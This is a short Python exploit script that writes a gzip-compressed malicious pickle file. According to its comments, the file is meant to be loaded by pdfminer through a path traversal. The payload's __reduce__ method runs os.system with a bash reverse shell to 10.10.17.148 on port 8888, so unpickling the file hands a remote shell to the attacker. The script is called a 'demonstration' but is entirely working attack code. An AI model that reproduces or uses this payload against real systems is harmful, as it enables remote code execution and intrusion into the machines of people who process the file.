#!/usr/bin/env python3
import pickle
import gzip
import os

ATTACKERIP = "10.10.17.148"
PORT = "8888"
def create_demo_pickle():
    print("Creating demonstration pickle file...")

    # Create payload that executes code AND returns a dict (as pdfminer expects)
    class EvilPayload:
        def __reduce__(self):
            # This function will be called during unpickling
            return (os.system, (f"bash -c 'bash -i >& /dev/tcp/{ATTACKERIP}/{PORT} 0>&1'",))

    # Create the pickle file that the path traversal would access
    target_path = "./malicious.pickle.gz"

    try:
        with gzip.open(target_path, 'wb') as f: pickle.dump(EvilPayload(), f)
        print(f"✓ Created demonstration pickle file: {target_path}")
        return target_path

    except Exception as e:
        print(f"✗ Error creating pickle file: {e}")
        return None

if __name__ == "__main__":
    create_demo_pickle()
